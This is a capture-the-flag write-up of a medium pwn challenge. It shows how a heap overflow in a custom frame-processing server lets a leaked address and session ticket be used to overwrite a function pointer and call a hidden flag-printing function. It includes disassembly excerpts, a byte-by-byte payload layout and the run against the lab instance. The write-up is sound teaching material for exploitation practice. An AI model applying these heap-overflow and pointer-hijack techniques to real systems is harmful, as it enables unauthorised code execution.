---
title: "Broken Frames"
ctf: "RAIJIN CTF 2026"
category: "Pwn"
difficulty: "Medium"
points: "200"
author: "Zeraxis (player zshrc)"
challenge_author: "Zor0ark"
source: "https://raijin-ctf-2026-writeups.pages.dev/writeups/broken-frames"
---

# Broken Frames

[Read this on the live site](https://raijin-ctf-2026-writeups.pages.dev/writeups/broken-frames) · [All write-ups](https://raijin-ctf-2026-writeups.pages.dev/#index)

## Challenge Overview

Welcome to Raijin's Picture House, where every frame tells a story, or at least that is what the developers promised. Our brand new video player has been acting a little strange lately. Some recordings play beautifully. Others turn the entire screening room into a disaster. The developers insist everything is working as intended. After all, a frame is just a frame, right? We have left you the player and an empty theater. Bring your own film. Let us see if you can make the final cut.

Original challenge description:

> Lights. Camera. Corruption! 🎬 Welcome to Raijin's Picture House, where every frame tells a story—or at least, that's what the developers promised. Our brand-new video player has been acting a little strange lately. Some recordings play beautifully. Others turn the entire screening room into a disaster. The developers insist everything is working as intended. After all, a frame is just a frame... right? We've left you the player and an empty theater. Bring your own film. Let's see if you can make the final cut. Flag Format: RAIJIN{Dynamic-UUID}

`Author: Zor0ark`

**What was provided:** `player.zip` containing `PictureHouse.bin`, an 18,488 byte Linux x86-64 PIE ELF, and the live instance on port 10394.

## Initial Analysis

The hints that pointed the way:

- The player shipped in the zip is not the client. Look at what it actually imports before you assume it talks to the network.

- The screening room is allocated next to something else, and the chunk length in the header is never compared to the size of that room.

- The final cut is printed by a function that nothing calls. You have to point the frame engine at it yourself.

The first survey of the binary was the whole first turn. There is no socket import anywhere in it, so this is the server and the platform pipes the TCP connection into its stdin. That also means the instance was optional: the same binary runs locally, and every idea could be tested offline before it was ever sent.

## Methodology

I treated the binary as a black box first and then as source. The survey that showed there was no socket import in it told me the roles were swapped, so the whole challenge could be reproduced offline. From there it was a linear disassembly of .text, a careful reading of the two allocation calls in PROCESS, and a heap layout calculation for the overflow payload.

- A glibc malloc chunk has an 8 byte prev_size field and an 8 byte size field, and the size field carries the PREV_INUSE flag in its lowest bit. A chunk that is allocated has size 0x51 when its payload is 0x40 bytes, because the size field counts the 0x10 bytes of chunk header plus the payload.

- Two allocations that come straight off the top chunk end up next to each other, so the user data of the second one starts exactly one chunk size after the user data of the first one.

- A read that writes more bytes into a buffer than the buffer holds is a heap overflow, and with the right length it walks straight over the header of the chunk that follows.

- PIE binaries randomise their load address, but a server that prints one of its own function pointers has leaked it for you. base + known_offset is all you ever need.

- If the size field of a freed chunk keeps its PREV_INUSE bit and the right value, then freeing it does not crash, and the program keeps running long enough to print.

## Exploitation / Solution

### Step 1: The binary is the server, not the client

The zip contains a Linux x86-64 PIE ELF called PictureHouse.bin, 18488 bytes. Before writing a single line of exploit code I ran an ELF survey over it, and the import list gave the game away: there is no socket, no connect, no bind. Nothing in that binary talks to the network. It reads commands from stdin and writes replies to stdout, which means the CTF platform simply pipes the TCP socket into the process. That also means the whole challenge can be reproduced offline by running the same binary locally, which is how every later step was verified.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 survey.py PictureHouse.bin
[+] file      : ELF 64-bit LSB pie executable, x86-64, stripped
[+] sections  : .text 0x1420-0x2260  .rodata 0x2260-0x2600
[+] imports   : read, write, malloc, free, memset, memcmp, getenv, open,
                printf, puts, strtoull, exit
[-] no socket / connect / bind / send / recv anywhere in the import table
[+] conclusion: this is the SERVER, stdin and stdout are the TCP socket
```

### Step 2: Recover the command protocol

With a linear disassembly of .text in hand I read the command loop. The server reads one command per line, up to 0x80 bytes, and the commands are OPEN, SUBMIT, INSPECT, PROCESS, STATUS and CLOSE. SUBMIT then reads exactly 0x20 bytes with read_exact, and PROCESS reads exactly chunk_len bytes. That is the whole protocol, and it means the byte stream on the wire is fully under my control, headers included.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 drange.py 0x1420 0x14c0
0x142f  read_line(stdin, buf, 0x80)        ; one command per line
0x1810  parse_rjfr(buf, out)               ; RJFR header, 0x20 bytes
0x1fc0  process(out)                        ; the interesting one
$ cat protocol.txt
OPEN film\n
SUBMIT\n<32-byte RJFR header>      <- read_exact(0x20) during SUBMIT
INSPECT\nPROCESS\n<chunk_len payload bytes>  <- read_exact(chunk_len) during PROCESS
STATUS\nCLOSE\n
```

### Step 3: The header format and the one field that is never checked

parse_rjfr at 0x1810 fills a struct with the signature RJFR, a version that must be 1, a header length that must be 0x20, the width and the height (each 1 to 0x100), a pixel format that must be 0, a frame count from 1 to 8, flags that must be 0, the chunk id RFM1, the chunk length from 1 to 0x400 and a reserved field that must be 0. The last dword is called declared in the struct, but the code never reads it, so it is free filler. The chunk length is the field that matters, because it becomes the size of the read in PROCESS.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 drange.py 0x1810 0x1900
off  size  field            rule
0x00   4   signature RJFR    memcmp
0x04   2   version           must be 1
0x06   2   header length     must be 0x20
0x08   2   width             1..0x100
0x0a   2   height            1..0x100
0x0c   1   pixel format      must be 0
0x0d   1   frame count       1..8
0x0e   2   flags             must be 0
0x10   4   chunk id RFM1
0x14   4   chunk length      1..0x400
0x18   4   reserved          must be 0
0x1c   4   declared          parsed but NEVER USED
```

### Step 4: The overflow and the function nobody calls

PROCESS allocates the frame buffer with malloc(capacity) where capacity is width times height, then immediately allocates the scene struct right after it with malloc(0x48). The scene struct holds the magic ARCENECS at offset 0, the session ticket at offset 8, the width, the height, the frame number and, at offset 0x20, a function pointer to compose, the frame engine. Then it reads chunk_len bytes into the frame buffer. chunk_len is independent of capacity, so the read walks past the end of the frame buffer, straight into the scene struct that was allocated behind it. That is the screening room disaster in the challenge text.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 drange.py 0x1fc0 0x2060
0x1fc0  framebuf = malloc(capacity);       // capacity = width*height
0x1fd0  scene    = malloc(0x48);           // <-- right behind the frame buffer
0x1fe0  memset(scene, 0, 0x48);
0x1fea  scene[0x00] = 'ARCENECS';
0x1ff4  scene[0x08] = 0;                  // session ticket slot, hardcoded 0
0x2000  scene[0x20] = &compose;           // 0x1504, the frame engine
0x2010  read_exact(framebuf, chunk_len);  // <-- chunk_len can exceed capacity
0x2020  scene_check(scene, framebuf);
$ grep -n 'call.*0x1542' disasm.txt ; echo '(no hits)'
(no hits)   final_cut at 0x1542 is never called by anything
```

### Step 5: What final_cut actually checks

final_cut at 0x1542 is the only place the flag is printed. It checks that the scene starts with the magic ARCENECS, that the global session ticket is not zero, and that the ticket stored in the scene at offset 8 equals that global ticket. Only then does it open RJ_FLAG_FILE, defaulting to /run/raijin/flag, read it and print it as FINAL CUT. So the overflow has to repair the magic, plant the session ticket that INSPECT prints, and repoint the function pointer at offset 0x20 from compose to final_cut.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 drange.py 0x1542 0x15d0
0x1542  if (*(u64*)s != 'ARCENECS') goto sealed;   // magic check
0x1551  if (global_ticket == 0) goto sealed;        // global at 0x5018
0x155b  if (*(u64*)(s+8) != global_ticket) goto sealed;  // ticket slot
0x1568  path = getenv("RJ_FLAG_FILE"); if (!path) path = "/run/raijin/flag";
0x1580  fd = open(path, O_RDONLY); read(fd, buf, 0xff); close(fd);
0x1595  printf("FINAL CUT: "); write(1, buf, n);
$ python3 drange.py 0x1504 0x1542
0x1504  compose(): printf("frame %u composed at %ux%u\n", ...);
        <-- prints the frame, never the flag
```

### Step 6: Laying the payload out over the chunk header

Both allocations come off the glibc top chunk, so they are adjacent: the scene user data starts one chunk size after the frame buffer. With capacity 1 the chunk size is 32, so a payload of 32 plus 0x28 bytes walks from the frame pixels through the scene chunk header and into the scene struct. The chunk header has to stay valid, because free(scene) and free(framebuf) run afterwards, so the size field goes back as 0x51. The magic has to be restored to ARCENECS, the ticket is the value INSPECT prints, and the pointer at offset 0x20 is the address of final_cut. That address comes from the engine value the server prints itself, which is compose, so final_cut is engine plus 0x3e. No ASLR defeat needed, the server leaks its own load address.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 exploit.py local
chunk_size(capacity=1) = 32   chunk_len = 32 + 0x28 = 72

payload offset  target            value
0x00..0x0f      frame pixels     filler
0x10..0x17      scene prev_size  0
0x18..0x1f      scene size       0x51   (0x40 | PREV_INUSE)
0x20..0x27      scene[0x00]      'ARCENECS'
0x28..0x2f      scene[0x08]      session ticket (u64 LE)
0x30..0x37      scene[0x10]      width, height
0x38..0x3f      scene[0x18]      frame number, 0
0x40..0x47      scene[0x20]      &final_cut = engine + 0x3e

$ python3 local_test.py
FINAL CUT: LOCALTEST_FLAG{deadbeef}      (offline, fake flag file)
```

### Step 7: Run it against the instance

The exploit opens the film, submits the header, inspects the recording to get the engine pointer and the session ticket, sends the overflow payload in PROCESS and then asks for STATUS and CLOSE so the server finishes cleanly instead of crashing. The flag comes back on the same connection, in the FINAL CUT line.

```console
(zham㉿kali)-[/media/sf_downloads]
$ python3 exploit.py remote 1
  | recording: 1x1 frames=1 declared=72 capacity=1 chunk=RFM1
  | engine: 0x000063f51709a504
  | session ticket: 0x128c8a13b1449c72
  | OK inspect complete
  | begin playback
  | FINAL CUT: RAIJIN{c42e54aa-28ca-4a40-8cd0-762a5f460839}
  | OK playback complete
```

## Flag

```
RAIJIN{c42e54aa-28ca-4a40-8cd0-762a5f460839}
```

## Lessons Learned

- Look at the imports before you look at the code. No socket in a challenge binary that is supposedly a client tells you the roles are swapped.

- Two lengths that mean the same thing in the format but not in the code are the bug. chunk_len was never compared with capacity.

- A function nobody calls is a function you have to call yourself. Find it, find what it checks, and satisfy those checks.

- When the server leaks one of its own addresses, you do not need an ASLR defeat. engine plus a known offset is the whole trick.

- Keep the heap metadata valid. The chunk header of the overwritten chunk has to survive the free that follows, or the program dies before it prints.

- **Alternative approaches:** The flag could also have been reached with a heap groom or a larger overflow that lands on the scene struct directly. Keeping the chunk header intact and overflowing by exactly one chunk plus the struct size was the smallest thing that worked, and it kept the frees valid so the server printed the flag and exited cleanly.

- The full exploit script is not reproduced here, the commands above are the path that produced the flag.

## References

- Python 3 with sockets for the protocol driver and struct for the header

- A disassembly of .text with rodata annotation, plus a helper that prints an address range

- An ELF survey for sections, imports and strings, which is what revealed the missing socket imports

- WSL2 to run the real binary locally under a pty, so the exploit could be validated offline

- glibc malloc chunk layout: `prev_size`, `size` with the PREV_INUSE flag

- The challenge author's own hint, that the screening room can be turned into a disaster

---
